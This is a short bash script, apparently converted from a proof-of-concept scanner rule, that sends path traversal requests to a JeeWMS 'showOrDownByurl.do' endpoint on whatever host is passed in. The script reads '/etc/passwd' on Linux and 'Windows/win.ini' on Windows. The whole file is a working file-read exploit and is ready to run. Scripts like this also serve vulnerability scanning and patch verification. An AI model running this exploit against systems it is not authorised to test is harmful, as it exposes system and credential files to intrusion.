#!/bin/bash
# Converted from pocs\jeewms-showordownbyurl-fileread.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/systemController/showOrDownByurl.do?down=&dbPath=../../../../../../etc/passwd"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe GET "$1/systemController/showOrDownByurl.do?down=&dbPath=../../../../../Windows/win.ini"
